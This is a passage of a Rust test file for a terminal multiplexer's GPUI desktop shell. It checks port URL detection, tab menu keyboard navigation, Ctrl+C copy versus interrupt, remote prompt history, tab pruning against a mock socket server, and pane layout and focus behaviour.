            .map(|tab| tab.focused)
            .collect::<Vec<_>>();
        assert_eq!(panes.len(), 2);
        for (index, pane) in panes.iter().enumerate() {
            let host = krill_app_core::hosts::HostId::Remote(format!("host-{index}"));
            s.layout.set_host(*pane, host.clone());
            let sid = 42;
            let (ours, _peer) = std::os::unix::net::UnixStream::pair().unwrap();
            let mut live = Live::new(Task::ready(()));
            live.pane.link(
                krill_proto::SessionId(sid),
                1,
                pane::Writer::spawn(ours).unwrap(),
                krill_proto::input::FEAT_INPUT,
                Now::get(),
            );
            s.live.insert(*pane, live);
            let screen = s.live[pane].pane.shown();
            let entries =
                krill_proto::orchestration::extract_local_urls(sid, "http://localhost:3000", false);
            s.ports_cache.borrow_mut().insert(
                (host, sid),
                super::popout::PortCache::from_result(&screen, String::new(), entries),
            );
        }
        let detected = s.detected_ports();
        assert_eq!(
            detected.len(),
            2,
            "same URL on two owners must produce two menu items"
        );
        assert_ne!(detected[0].0, detected[1].0);
        // Disconnecting a host must not fall through to opening a local loopback URL.
        s.open_terminal_url(panes[0], "http://localhost:3000", cx);
        assert!(s.notice.is_some());
        s.layout
            .set_host(panes[0], krill_app_core::hosts::HostId::Local);
        assert_eq!(s.detected_ports().len(), 1, "stale host cache is excluded");
    });
}

/// 새 프레임이 올 때마다 화면 객체가 바뀐다. 다음 감지 결과가 오기 전에도 직전 URL은 남아야
/// 상태바 포트 버튼이 몇 초마다 깜빡이지 않는다.
#[gpui::test]
fn ports_stay_listed_until_the_next_detection_replaces_them(cx: &mut TestAppContext) {
    use krill_proto::screen::{Cell, Op, Revision, Seq, encode_update};
    fn paint(s: &mut Shell, pane: krill_app_core::layout::PaneId, rev: u64, text: &str) {
        let cells = text
            .chars()
            .map(|ch| Cell {
                ch,
                ..Default::default()
            })
            .collect();
        let ops = vec![
            Op::Reset { cols: 40, lines: 2 },
            Op::Line { line: 0, cells },
        ];
        for frame in encode_update(Revision(rev), Seq(rev), ops).unwrap() {
            let (kind, body) = krill_proto::ipc::read_frame(&mut &frame[..])
                .unwrap()
                .unwrap();
            let live = s.live.get_mut(&pane).unwrap();
            live.pane.frame(kind, &body).unwrap();
        }
    }
    let poll = |cx: &mut VisualTestContext| {
        cx.executor().advance_clock(Duration::from_secs(1));
        cx.run_until_parked();
    };
    let (view, cx) = open(cx, state_path("ports-stable"));
    cx.run_until_parked();
    let pane = view.update(cx, |s, _| {
        let pane = s.layout.tabs()[0].focused;
        let (ours, _peer) = std::os::unix::net::UnixStream::pair().unwrap();
        let mut live = Live::new(Task::ready(()));
        live.pane.link(
            krill_proto::SessionId(42),
            1,
            pane::Writer::spawn(ours).unwrap(),
            krill_proto::input::FEAT_INPUT,
            Now::get(),
        );
        s.live.insert(pane, live);
        paint(s, pane, 1, "Local: http://localhost:3000");
        pane
    });
    poll(cx);
    view.update(cx, |s, _| {
        assert_eq!(s.detected_ports().len(), 1);
        let before = s.live[&pane].pane.shown();
        paint(s, pane, 2, "Local: http://localhost:3000 |");
        assert!(!Rc::ptr_eq(&before, &s.live[&pane].pane.shown()));
        assert_eq!(
            s.detected_ports().len(),
            1,
            "a new frame must not hide the URL before the next detection"
        );
    });
    poll(cx);
    view.update(cx, |s, _| {
        assert_eq!(s.detected_ports().len(), 1);
        paint(s, pane, 3, "ready");
    });
    poll(cx);
    view.update(cx, |s, _| {
        assert!(
            s.detected_ports().is_empty(),
            "a URL that left the screen is dropped by the next detection"
        );
    });
}

#[gpui::test]
fn tab_menu_home_end_arrows_space_escape_skip_disabled(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("tab-menu-boundaries"));
    cx.run_until_parked();
    let tab = cx.debug_bounds("session-tab-0").unwrap().center();
    cx.simulate_mouse_down(tab, MouseButton::Right, Modifiers::default());
    cx.run_until_parked();
    cx.simulate_keystrokes("home");
    cx.run_until_parked();
    let first = cx.update(|w, cx| w.focused(cx).unwrap());
    cx.simulate_keystrokes("down");
    cx.run_until_parked();
    let second = cx.update(|w, cx| w.focused(cx).unwrap());
    assert_ne!(first, second);
    cx.simulate_keystrokes("up");
    cx.run_until_parked();
    assert_eq!(first, cx.update(|w, cx| w.focused(cx).unwrap()));
    cx.simulate_keystrokes("end");
    cx.run_until_parked();
    let last = cx.update(|w, cx| {
        assert!(view.read(cx).tab_menu_focus.contains_focused(w, cx));
        w.focused(cx).unwrap()
    });
    assert_ne!(first, last);
    cx.simulate_keystrokes("down");
    cx.run_until_parked();
    assert_eq!(first, cx.update(|w, cx| w.focused(cx).unwrap()));
    cx.simulate_keystrokes("up");
    cx.run_until_parked();
    assert_eq!(last, cx.update(|w, cx| w.focused(cx).unwrap()));
    // A sole unpinned session has exactly pin, rename, close and the color
    // swatches. Close-other/right/left/editors are visible but disabled.
    cx.simulate_keystrokes("home");
    cx.run_until_parked();
    let mut stops = vec![cx.update(|w, cx| w.focused(cx).unwrap())];
    loop {
        cx.simulate_keystrokes("down");
        cx.run_until_parked();
        let handle = cx.update(|w, cx| {
            assert!(view.read(cx).tab_menu_focus.contains_focused(w, cx));
            w.focused(cx).unwrap()
        });
        if handle == first {
            break;
        }
        assert!(!stops.contains(&handle));
        stops.push(handle);
        assert!(stops.len() < 30);
    }
    assert_eq!(stops.len(), 4 + krill_app_core::layout::TabColor::ALL.len());
    cx.simulate_keystrokes("space");
    cx.simulate_event(gpui::KeyUpEvent {
        keystroke: gpui::Keystroke::parse("space").unwrap(),
    });
    cx.run_until_parked();
    assert!(layout_of(&view, cx).is_tab_pinned(0));
    assert!(cx.debug_bounds("tab-context-menu").is_none());
    cx.simulate_mouse_down(tab, MouseButton::Right, Modifiers::default());
    cx.run_until_parked();
    cx.simulate_keystrokes("home");
    cx.run_until_parked();
    cx.simulate_keystrokes("tab shift-tab escape");
    cx.run_until_parked();
    assert!(cx.debug_bounds("tab-context-menu").is_none());
    cx.update(|w, cx| assert!(!view.read(cx).tab_menu_focus.is_focused(w)));
}

#[gpui::test]
fn sticky_prompt_bar_uses_polled_remote_history_with_colliding_session_id(cx: &mut TestAppContext) {
    use krill_app_core::hosts::{HostId, HostStatus};
    use krill_app_core::sidebar::{PromptHistories, Source};
    struct RemotePrompts;
    impl Source for RemotePrompts {
        fn fetch(&self) -> std::io::Result<sidebar::Snapshot> {
            Ok(sidebar::Snapshot {
                sessions: vec![sidebar::Session {
                    id: SessionId(501),
                    status: krill_proto::control::AgentStatus::UNKNOWN,
                    worktree: None,
                    cwd: None,
                    account: None,
                }],
                trees: std::collections::BTreeMap::new(),
            })
        }
        fn prompt_histories(&self) -> PromptHistories {
            let mut history = krill_proto::git::SessionPromptHistory::default();
            history.record_turn("Remote host user request", 10_000_000_000);
            [(SessionId(501), history)].into()
        }
    }
    let (view, cx) = open(cx, state_path("remote-sticky-prompts"));
    let pane = cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            let pane = s.layout.focused().unwrap();
            s.layout.set_host(pane, HostId::Remote("studio".into()));
            s.layout.set_session(pane, SessionId(501));
            s.sidebar.update(cx, |sb, cx| {
                sb.record_local_prompt(SessionId(501), "Unrelated local user request", cx);
                sb.set_remote_host_source(
                    "studio",
                    "Studio",
                    HostStatus::Connected,
                    std::sync::Arc::new(RemotePrompts),
                    cx,
                );
            });
            cx.notify();
            pane
        })
    });
    cx.run_until_parked();
    cx.update(|window, cx| window.draw(cx).clear(cx));
    cx.update(|_, cx| {
        let sb = view.read(cx).sidebar.read(cx);
        assert_eq!(
            sb.session_prompt_history_on(&HostId::Remote("studio".into()), SessionId(501))
                .unwrap()
                .single_line_summary()
                .as_deref(),
            Some("Remote host user request")
        );
        assert_eq!(
            sb.session_prompt_history_on(&HostId::Local, SessionId(501))
                .unwrap()
                .single_line_summary()
                .as_deref(),
            Some("Unrelated local user request")
        );
    });
    let bar: &'static str = format!("sticky-prompt-bar-{}", pane.get()).leak();
    let copy: &'static str = format!("sticky-prompt-copy-{}", pane.get()).leak();
    let item: &'static str = format!("sticky-prompt-turn-item-{}-0", pane.get()).leak();
    let copy_bounds = cx.debug_bounds(copy).expect("remote prompt copy button");
    cx.simulate_click(copy_bounds.center(), Modifiers::default());
    cx.run_until_parked();
    assert_eq!(
        cx.read_from_clipboard().and_then(|item| item.text()),
        Some("Remote host user request".into())
    );
    let bar_bounds = cx.debug_bounds(bar).expect("remote prompt bar");
    cx.simulate_click(bar_bounds.center(), Modifiers::default());
    cx.run_until_parked();
    assert!(cx.debug_bounds(item).is_some(), "remote timeline must open");
}

#[gpui::test]
fn ctrl_c_copies_selected_terminal_text_without_sending_sigint_and_interrupts_when_unselected(
    cx: &mut TestAppContext,
) {
    use krill_proto::input::Input;
    use krill_proto::screen::{Cell, Msg as _, Op, Revision, Seq, encode_update};

    let (view, cx) = open(cx, state_path("ctrl-c-selection"));
    let (ours, mut theirs) = UnixStream::pair().unwrap();
    theirs
        .set_read_timeout(Some(Duration::from_millis(150)))
        .unwrap();
    let pane = layout_of(&view, cx).active_tab().focused;
    let cells = "copy-me"
        .chars()
        .map(|ch| Cell {
            ch,
            ..Cell::default()
        })
        .collect::<Vec<_>>();
    cx.update(|window, cx| {
        view.update(cx, |s, cx| {
            s.focus.focus(window, cx);
            s.attach_test(pane, krill_proto::SessionId(77), ours, cx);
            let ops = vec![
                Op::Reset { cols: 20, lines: 4 },
                Op::Line { line: 0, cells },
            ];
            let frame = &encode_update(Revision(1), Seq(0), ops).unwrap()[0];
            let (k, body) = ipc::read_frame(&mut &frame[..]).unwrap().unwrap();
            assert!(s.on_frame(pane, k, &body, cx));
            let l = s.live.get_mut(&pane).unwrap();
            l.selection = Some(Anchored {
                anchor: (0, 0),
                head: (0, 6),
                block: false,
            });
            l.selecting = true;
            assert!(s.select_end(pane, cx));
        });
    });
    cx.run_until_parked();
    assert_eq!(
        cx.update(|_, cx| view.read(cx).live[&pane].selected_text()),
        Some("copy-me".to_owned())
    );

    // 1. 선택 영역이 있을 때 Ctrl+C는 클립보드로 복사하고 선택을 해제하며 PTY에 0x03(SIGINT)을 보내지 않는다.
    cx.simulate_keystrokes("ctrl-c");
    cx.run_until_parked();
    assert_eq!(
        cx.read_from_clipboard().and_then(|c| c.text()).as_deref(),
        Some("copy-me")
    );
    assert_eq!(
        cx.update(|_, cx| view.read(cx).live[&pane].selected_text()),
        None
    );

    // 2. 선택 영역이 없을 때 Ctrl+C는 기존처럼 PTY에 0x03(SIGINT)을 보낸다.
    cx.simulate_keystrokes("ctrl-c");
    cx.run_until_parked();
    let (k, body) = ipc::read_frame(&mut theirs).unwrap().unwrap();
    let input = Input::decode(k, &body).unwrap();
    assert_eq!(input.bytes, vec![0x03]);
}

#[gpui::test]
fn vertical_mouse_wheel_over_tab_bar_scrolls_tabs_horizontally(cx: &mut TestAppContext) {
    let (_view, cx) = open(cx, state_path("tab-wheel-scroll"));
    for _ in 0..15 {
        cx.simulate_keystrokes("cmd-t");
    }
    cx.simulate_keystrokes("cmd-1");
    cx.run_until_parked();
    cx.update(|window, cx| window.draw(cx).clear(cx));

    let tab0_before = cx.debug_bounds("session-tab-0").expect("session-tab-0");
    cx.simulate_event(gpui::ScrollWheelEvent {
        position: tab0_before.center(),
        delta: gpui::ScrollDelta::Pixels(gpui::point(px(0.), px(-120.))),
        modifiers: Modifiers::default(),
        touch_phase: gpui::TouchPhase::Moved,
    });
    cx.run_until_parked();
    cx.update(|window, cx| window.draw(cx).clear(cx));

    let tab0_scrolled = cx
        .debug_bounds("session-tab-0")
        .expect("session-tab-0 after wheel down");
    assert!(
        tab0_scrolled.left() < tab0_before.left(),
        "vertical mouse wheel down over tab bar should scroll tabs right: before={:?}, after={:?}",
        tab0_before.left(),
        tab0_scrolled.left()
    );

    cx.simulate_event(gpui::ScrollWheelEvent {
        position: tab0_before.center(),
        delta: gpui::ScrollDelta::Pixels(gpui::point(px(0.), px(120.))),
        modifiers: Modifiers::default(),
        touch_phase: gpui::TouchPhase::Moved,
    });
    cx.run_until_parked();
    cx.update(|window, cx| window.draw(cx).clear(cx));

    let tab0_back = cx
        .debug_bounds("session-tab-0")
        .expect("session-tab-0 after wheel up");
    assert!(
        tab0_back.left() > tab0_scrolled.left(),
        "vertical mouse wheel up over tab bar should scroll tabs left: scrolled={:?}, back={:?}",
        tab0_scrolled.left(),
        tab0_back.left()
    );
}

#[gpui::test]
fn clicking_observed_closed_tab_prunes_without_infinite_retry_or_respawn(cx: &mut TestAppContext) {
    use krill_app_core::hosts::HostId;
    use krill_proto::control::{
        FEAT_AGENTS, FEAT_COLD, FEAT_CONTROL, FEAT_RESUME, Failure, Info, Reply, Request,
    };
    use krill_proto::screen::Msg as _;
    use std::io::Write as _;
    use std::sync::atomic::{AtomicUsize, Ordering};

    struct Memory(sidebar::Snapshot);
    impl sidebar::Source for Memory {
        fn fetch(&self) -> std::io::Result<sidebar::Snapshot> {
            Ok(self.0.clone())
        }
    }

    let snapshot_for = |ids: &[u64]| sidebar::Snapshot {
        sessions: ids
            .iter()
            .map(|&id| sidebar::Session {
                id: SessionId(id),
                status: krill_proto::control::AgentStatus::UNKNOWN,
                worktree: Some("/work/a".into()),
                cwd: Some("/work/a".into()),
                account: None,
            })
            .collect(),
        trees: std::collections::BTreeMap::from([(
            PathBuf::from("/work"),
            vec![PathBuf::from("/work/a")],
        )]),
    };

    let sock_path = PathBuf::from(format!(
        "/tmp/kr-observed-closed-click-{}.sock",
        std::process::id()
    ));
    std::fs::remove_file(&sock_path).ok();
    let listener = std::os::unix::net::UnixListener::bind(&sock_path).unwrap();
    let agent_launch_calls = Arc::new(AtomicUsize::new(0));
    let resume_or_create_calls = Arc::new(AtomicUsize::new(0));
    let launch_bg = Arc::clone(&agent_launch_calls);
    let spawn_bg = Arc::clone(&resume_or_create_calls);
    let stop = Arc::new(std::sync::atomic::AtomicBool::new(false));
    let stop_bg = Arc::clone(&stop);
    std::thread::spawn(move || {
        for stream in listener.incoming() {
            let Ok(mut stream) = stream else { return };
            if stop_bg.load(Ordering::SeqCst) {
                return;
            }
            let launch_bg = Arc::clone(&launch_bg);
            let spawn_bg = Arc::clone(&spawn_bg);
            std::thread::spawn(move || {
                let hello = krill_proto::ipc::ServerHello {
                    proto_min: krill_proto::ipc::PROTO_MIN,
                    proto_max: krill_proto::ipc::PROTO_MAX,
                    features: FEAT_CONTROL | FEAT_AGENTS | FEAT_COLD | FEAT_RESUME,
                    build: "test".into(),
                    instance_id: 1,
                };
                if stream.write_all(&hello.encode().unwrap()).is_err() {
                    return;
                }
                let Ok(Some(_)) = krill_proto::ipc::read_frame(&mut stream) else {
                    return;
                };
                while let Ok(Some((kind, body))) = krill_proto::ipc::read_frame(&mut stream) {
                    let reply = match Request::decode(kind, &body) {
                        Ok(Request::AgentLaunch {
                            session: SessionId(502),
                        }) => {
                            launch_bg.fetch_add(1, Ordering::SeqCst);
                            Reply::Failed(Failure::NoSession)
                        }
                        Ok(Request::List) => Reply::Sessions(vec![Info {
                            session: SessionId(501),
                            pid: 1,
                            status: None,
                        }]),
                        Ok(Request::Cold {
                            session: SessionId(502),
                        }) => Reply::Failed(Failure::NoSession),
                        Ok(Request::Resume { .. } | Request::Create(_)) => {
                            spawn_bg.fetch_add(1, Ordering::SeqCst);
                            Reply::Failed(Failure::NoSession)
                        }
                        _ => Reply::Failed(Failure::BadRequest),
                    };
                    if stream.write_all(&reply.encode().unwrap()).is_err() {
                        return;
                    }
                }
            });
        }
    });

    let (view, cx) = open(cx, state_path("observed-closed-click"));
    let tab1_pane = cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            let launch = Create {
                account: None,
                program: Program::Login,
                cwd: b"/work/a".to_vec(),
                cols: 80,
                rows: 24,
            };
            let tab0_pane = s.layout.active_tab().focused;
            s.layout.set_launch(tab0_pane, launch.clone());
            s.layout.set_session(tab0_pane, SessionId(501));
            s.layout.new_tab();
            let tab1_pane = s.layout.active_tab().focused;
            s.layout.set_launch(tab1_pane, launch);
            s.layout.set_session(tab1_pane, SessionId(502));
            s.layout.activate(0);
            s.sidebar.update(cx, |sidebar, cx| {
                sidebar.connect_source(Arc::new(Memory(snapshot_for(&[501, 502]))), cx);
            });
            tab1_pane
        })
    });
    cx.run_until_parked();

    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            assert!(
                s.observed_sessions
                    .contains(&(HostId::Local, SessionId(502)))
            );
            s.sidebar.update(cx, |sidebar, cx| {
                sidebar.connect_source(Arc::new(Memory(snapshot_for(&[501]))), cx);
            });
        });
    });
    cx.run_until_parked();

    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.paths = Some(Paths {
                socket: sock_path.clone(),
                holder: PathBuf::new(),
                krilld: PathBuf::new(),
            });
            s.link = Link::Up;
            s.change(true, cx, |l| l.activate(1));
            s.sync(cx);
        });
    });
    cx.run_until_parked();
    cx.executor().advance_clock(Duration::from_millis(500));
    cx.run_until_parked();

    stop.store(true, Ordering::SeqCst);
    std::os::unix::net::UnixStream::connect(&sock_path).ok();
    std::fs::remove_file(&sock_path).ok();

    cx.update(|_, cx| {
        view.read_with(cx, |s, _| {
            assert!(!s.layout.pane_exists(tab1_pane));
        });
    });
    assert_eq!(resume_or_create_calls.load(Ordering::SeqCst), 0);
}

#[gpui::test]
fn settled_attempt_fencing_drops_stale_completion_after_pane_rebind(cx: &mut TestAppContext) {
    use krill_app_core::hosts::{HostId, HostTarget};

    struct Memory(sidebar::Snapshot);
    impl sidebar::Source for Memory {
        fn fetch(&self) -> std::io::Result<sidebar::Snapshot> {
            Ok(self.0.clone())
        }
    }

    let (view, cx) = open(cx, state_path("settled-attempt-fencing"));
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            let paths = Paths {
                socket: "/tmp/kr-fencing-unused.sock".into(),
                holder: PathBuf::new(),
                krilld: PathBuf::new(),
            };
            s.paths = Some(paths.clone());
            let target = HostTarget::local(paths);
            let pane = s.layout.active_tab().focused;
            s.layout.set_session(pane, SessionId(610));
            s.live.insert(pane, Live::new(Task::ready(())));
            s.restarting_panes.insert(pane);
            let snapshot = sidebar::Snapshot {
                sessions: [610_u64, 620]
                    .into_iter()
                    .map(|id| sidebar::Session {
                        id: SessionId(id),
                        status: krill_proto::control::AgentStatus::UNKNOWN,
                        worktree: Some("/work/a".into()),
                        cwd: Some("/work/a".into()),
                        account: None,
                    })
                    .collect(),
                trees: std::collections::BTreeMap::from([(
                    PathBuf::from("/work"),
                    vec![PathBuf::from("/work/a")],
                )]),
            };
            s.sidebar.update(cx, |sidebar, cx| {
                sidebar.connect_source(Arc::new(Memory(snapshot)), cx);
            });

            let stale_attempt = SettledAttempt {
                layout_session: Some(SessionId(610)),
                target,
                had_registered_target: true,
            };
            s.layout.set_session(pane, SessionId(620));

            let next = s.settled_for_attempt(
                pane,
                &stale_attempt,
                Err(pane::failure_to_io_error(
                    krill_proto::control::Failure::NoSession,
                )),
                cx,
            );
            assert!(matches!(next, Next::Retry));
            assert!(!s.restarting_panes.contains(&pane));
            assert!(s.layout.pane_exists(pane));
            assert_eq!(s.layout.session(pane), Some(SessionId(620)));
            assert!(!s.gone_sessions.contains(&(HostId::Local, SessionId(610))));
            assert!(!s.gone_sessions.contains(&(HostId::Local, SessionId(620))));

            let next_live = s.settled_for_attempt(
                pane,
                &stale_attempt,
                Ok(Got::Live {
                    session: SessionId(610),
                    linked: Err(std::io::ErrorKind::TimedOut.into()),
                    prior_cold: None,
                }),
                cx,
            );
            assert!(matches!(next_live, Next::Retry));
            assert_eq!(s.layout.session(pane), Some(SessionId(620)));

            s.layout.set_host(pane, HostId::Remote("r1".into()));
            let next_host_changed = s.settled_for_attempt(
                pane,
                &stale_attempt,
                Ok(Got::Live {
                    session: SessionId(610),
                    linked: Err(std::io::ErrorKind::TimedOut.into()),
                    prior_cold: None,
                }),
                cx,
            );
            assert!(matches!(next_host_changed, Next::Gone));
        });
    });
}

#[test]
fn column_widths_fit_resized_windows_without_changing_preferences() {
    assert_eq!(fitted_column_widths(px(1200.), 240., 280.), (240., 280.));
    for width in [360., 640., 800.] {
        for (sidebar, panel) in [(240., 280.), (1200., 800.), (0., 800.), (1200., 0.)] {
            let (left, right) = fitted_column_widths(px(width), sidebar, panel);
            let dividers = f32::from(u8::from(sidebar > 0.) + u8::from(panel > 0.));
            assert!(left <= sidebar && right <= panel);
            assert!(
                width - left - right - f32::from(DIVIDER_GRAB) * dividers
                    >= layout::MIN_PANE_PX - 0.001
            );
        }
    }
}

#[gpui::test]
fn resized_shell_keeps_center_between_visible_columns(cx: &mut TestAppContext) {
    let (view, visual) = open(cx, state_path("resized-layout-columns"));
    view.update(visual, |shell, cx| {
        shell.layout.sidebar_width = 800.;
        shell.layout.panel_width = 800.;
        shell.sidebar_collapsed = false;
        shell.panel_collapsed = false;
        cx.notify();
    });
    visual.simulate_resize(gpui::size(px(640.), px(480.)));
    visual.run_until_parked();
    let sidebar = visual.debug_bounds("sidebar-column").unwrap();
    let center = visual.debug_bounds("terminal-surface").unwrap();
    let panel = visual.debug_bounds("panel-column").unwrap();
    assert!(center.size.width >= px(layout::MIN_PANE_PX) - px(0.001));
    assert!(center.left() >= sidebar.right());
    assert!(panel.left() >= center.right());
    assert!(panel.right() <= px(640.));
    view.read_with(visual, |shell, _| {
        assert_eq!(shell.layout.sidebar_width.to_bits(), 800_f32.to_bits());
        assert_eq!(shell.layout.panel_width.to_bits(), 800_f32.to_bits());
    });
}

#[gpui::test]
fn narrow_mobile_modal_keeps_qr_inside_without_losing_sidebar_preferences(cx: &mut TestAppContext) {
    let (view, visual) = open(cx, state_path("mobile-page-sidebar-budget"));
    view.update(visual, |shell, cx| {
        shell.layout.sidebar_width = 260.;
        shell.sidebar_collapsed = false;
        shell.open_mobile_page(None, cx);
    });
    for width in [360., 480., 800.] {
        visual.simulate_resize(gpui::size(px(width), px(900.)));
        visual.run_until_parked();
        let page = visual.debug_bounds("mobile-page").unwrap();
        let qr = visual.debug_bounds("mobile-page-qr-empty").unwrap();
        assert!(page.left() >= px(0.) && page.right() <= px(width));
        assert!(qr.left() >= page.left() && qr.right() <= page.right());
        view.read_with(visual, |shell, _| {
            assert!(!shell.sidebar_collapsed);
            assert_eq!(shell.layout.sidebar_width.to_bits(), 260_f32.to_bits());
        });
    }
}

fn card_bounds(cx: &mut VisualTestContext, id: PaneId, state: &str) -> Option<Bounds<Pixels>> {
    let sel: &'static str = Box::leak(format!("pane-card-{}-{state}", id.get()).into_boxed_str());
    cx.debug_bounds(sel)
}

#[gpui::test]
fn pane_card_focus_ring_tracks_terminal_file_and_chat_panes(cx: &mut TestAppContext) {
    let dir = std::env::temp_dir().join(format!("mk-pane-focus-{}", std::process::id()));
    std::fs::remove_dir_all(&dir).ok();
    std::fs::create_dir_all(&dir).unwrap();
    let rs_file = dir.join("sample.rs");
    std::fs::write(&rs_file, "fn main() {}\n").unwrap();

    let (view, cx) = open(cx, dir.join("layout.bin"));
    cx.update(|window, _| window.activate_window());
    cx.run_until_parked();

    let p0 = layout_of(&view, cx).active_tab().focused;
    let p0_header: &'static str = Box::leak(format!("pane-header-{}", p0.get()).into_boxed_str());
    assert!(card_bounds(cx, p0, "active").is_some());
    assert!(cx.debug_bounds(p0_header).is_some());
    assert!(cx.debug_bounds("pane-split-right-0").is_some());
    assert!(cx.debug_bounds("pane-close-0").is_none());

    cx.simulate_keystrokes("cmd-d");
    cx.run_until_parked();
    let p1 = layout_of(&view, cx).active_tab().focused;
    assert_ne!(p0, p1);
    assert!(card_bounds(cx, p1, "active").is_some());
    assert!(card_bounds(cx, p0, "inactive").is_some());

    let c0 = card_bounds(cx, p0, "inactive").unwrap().center();
    cx.simulate_click(c0, Modifiers::default());
    cx.run_until_parked();
    assert_eq!(layout_of(&view, cx).focused(), Some(p0));
    assert!(card_bounds(cx, p0, "active").is_some());
    assert!(card_bounds(cx, p1, "inactive").is_some());

    let rs_path = rs_file.clone();
    cx.update(|_, cx| {
        view.update(cx, |s, cx| s.open_file(rs_path, cx));
    });
    cx.run_until_parked();
    let file_pane = layout_of(&view, cx).active_tab().focused;
    assert!(cx.update(|window, cx| view.read(cx).is_editor_focused(window, cx)));
    assert!(card_bounds(cx, file_pane, "active").is_some());

    cx.simulate_keystrokes("cmd-d");
    cx.run_until_parked();
    let term_pane = layout_of(&view, cx).active_tab().focused;
    assert_ne!(file_pane, term_pane);
    assert!(!cx.update(|window, cx| view.read(cx).is_editor_focused(window, cx)));
    assert!(card_bounds(cx, term_pane, "active").is_some());
    assert!(card_bounds(cx, file_pane, "inactive").is_some());

    let cf = card_bounds(cx, file_pane, "inactive").unwrap().center();
    cx.simulate_click(cf, Modifiers::default());
    cx.run_until_parked();
    assert_eq!(layout_of(&view, cx).focused(), Some(file_pane));
    assert!(cx.update(|window, cx| view.read(cx).is_editor_focused(window, cx)));
    assert!(card_bounds(cx, file_pane, "active").is_some());
    assert!(card_bounds(cx, term_pane, "inactive").is_some());

    let (ours, _theirs) = UnixStream::pair().unwrap();
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.attach_test(term_pane, SessionId(77), ours, cx);
            s.layout.set_session(term_pane, SessionId(77));
            s.layout.set_chat_view(term_pane, true);
            cx.notify();
        });
    });
    cx.run_until_parked();
    assert!(card_bounds(cx, term_pane, "inactive").is_some());

    let chat_center = cx.debug_bounds("desktop-chat-overlay").unwrap().center();
    cx.simulate_click(chat_center, Modifiers::default());
    cx.run_until_parked();
    assert_eq!(layout_of(&view, cx).focused(), Some(term_pane));
    assert!(cx.update(|window, cx| view.read(cx).chat_pane_has_focus(term_pane, window, cx)));
    assert!(card_bounds(cx, term_pane, "active").is_some());
    assert!(card_bounds(cx, file_pane, "inactive").is_some());

    cx.update(|_, cx| {
        view.update(cx, Shell::toggle_chat_view);
    });
    cx.run_until_parked();
    assert!(card_bounds(cx, term_pane, "active").is_some());

    std::fs::remove_dir_all(&dir).ok();
}

#[gpui::test]
fn pane_card_focus_ring_demotes_to_retained_under_overlays_search_and_inactive_window(
    cx: &mut TestAppContext,
) {
    let (view, cx) = open(cx, state_path("pane-focus-retained"));
    cx.update(|window, _| window.activate_window());
    cx.run_until_parked();

    let p0 = layout_of(&view, cx).active_tab().focused;
    let (ours, _theirs) = UnixStream::pair().unwrap();
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.attach_test(p0, SessionId(88), ours, cx);
            s.layout.set_session(p0, SessionId(88));
        });
    });
    cx.simulate_keystrokes("cmd-d");
    cx.run_until_parked();
    let p1 = layout_of(&view, cx).active_tab().focused;
    let c0 = card_bounds(cx, p0, "inactive").unwrap().center();
    cx.simulate_click(c0, Modifiers::default());
    cx.run_until_parked();
    assert!(card_bounds(cx, p0, "active").is_some());
    assert!(card_bounds(cx, p1, "inactive").is_some());

    cx.simulate_keystrokes("cmd-j");
    cx.run_until_parked();
    assert!(card_bounds(cx, p0, "retained").is_some());
    assert!(card_bounds(cx, p1, "inactive").is_some());
    cx.simulate_keystrokes("escape");
    cx.run_until_parked();
    assert!(card_bounds(cx, p0, "active").is_some());

    cx.simulate_keystrokes("cmd-p");
    cx.run_until_parked();
    assert!(card_bounds(cx, p0, "retained").is_some());
    cx.simulate_keystrokes("escape");
    cx.run_until_parked();
    assert!(card_bounds(cx, p0, "active").is_some());

    cx.simulate_keystrokes("cmd-f");
    cx.run_until_parked();
    assert!(card_bounds(cx, p0, "retained").is_some());
    cx.simulate_keystrokes("escape");
    cx.run_until_parked();
    assert!(card_bounds(cx, p0, "active").is_some());

    cx.update(|window, cx| {
        window.dispatch_action(Box::new(FocusSidebar), cx);
    });
    cx.run_until_parked();
    assert!(card_bounds(cx, p0, "retained").is_some());
    let c0 = card_bounds(cx, p0, "retained").unwrap().center();
    cx.simulate_click(c0, Modifiers::default());
    cx.run_until_parked();
    assert!(card_bounds(cx, p0, "active").is_some());

    cx.update(|_, cx| {
        view.update(cx, |s, cx| s.on_window_active_changed(false, cx));
    });
    cx.run_until_parked();
    assert!(card_bounds(cx, p0, "retained").is_some());

    cx.update(|_, cx| {
        view.update(cx, |s, cx| s.on_window_active_changed(true, cx));
    });
    cx.run_until_parked();
    assert!(card_bounds(cx, p0, "active").is_some());
}

#[gpui::test]
fn pane_card_stage_geometry_split_reset_and_flush_guards(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("pane-card-geometry"));
    cx.update(|window, _| window.activate_window());
    cx.run_until_parked();

    let p0 = layout_of(&view, cx).active_tab().focused;
    cx.simulate_keystrokes("cmd-d");
    cx.run_until_parked();
    let p1 = layout_of(&view, cx).active_tab().focused;

    let surface = cx.debug_bounds("terminal-surface").unwrap();
    let stage = cx.debug_bounds("pane-card-stage").unwrap();
    let card0 = card_bounds(cx, p0, "inactive").unwrap();
    let card1 = card_bounds(cx, p1, "active").unwrap();
    let gutter = cx.debug_bounds("split-[]").unwrap();
    let gap = f32::from(krill_app_core::ui::PANE_GAP);

    assert_eq!(stage, surface);
    assert!((f32::from(card0.left() - surface.left()) - gap).abs() < 0.01);
    assert!((f32::from(surface.right() - card1.right()) - gap).abs() < 0.01);
    assert!((f32::from(card0.top() - surface.top()) - gap).abs() < 0.01);
    assert!((f32::from(surface.bottom() - card0.bottom()) - gap).abs() < 0.01);
    assert!((f32::from(card1.left() - card0.right()) - gap).abs() < 0.01);
    assert!((f32::from(gutter.size.width) - gap).abs() < 0.01);
    assert!((f32::from(card0.size.width - card1.size.width)).abs() < 0.5);

    let target_x = surface.left() + px(180.);
    drag(cx, gutter.center(), point(target_x, gutter.center().y));
    let moved = cx.debug_bounds("split-[]").unwrap();
    assert!((f32::from(moved.center().x - target_x)).abs() < 1.0);

    let center = moved.center();
    cx.simulate_event(gpui::MouseDownEvent {
        position: center,
        button: MouseButton::Left,
        modifiers: Modifiers::default(),
        click_count: 2,
        first_mouse: false,
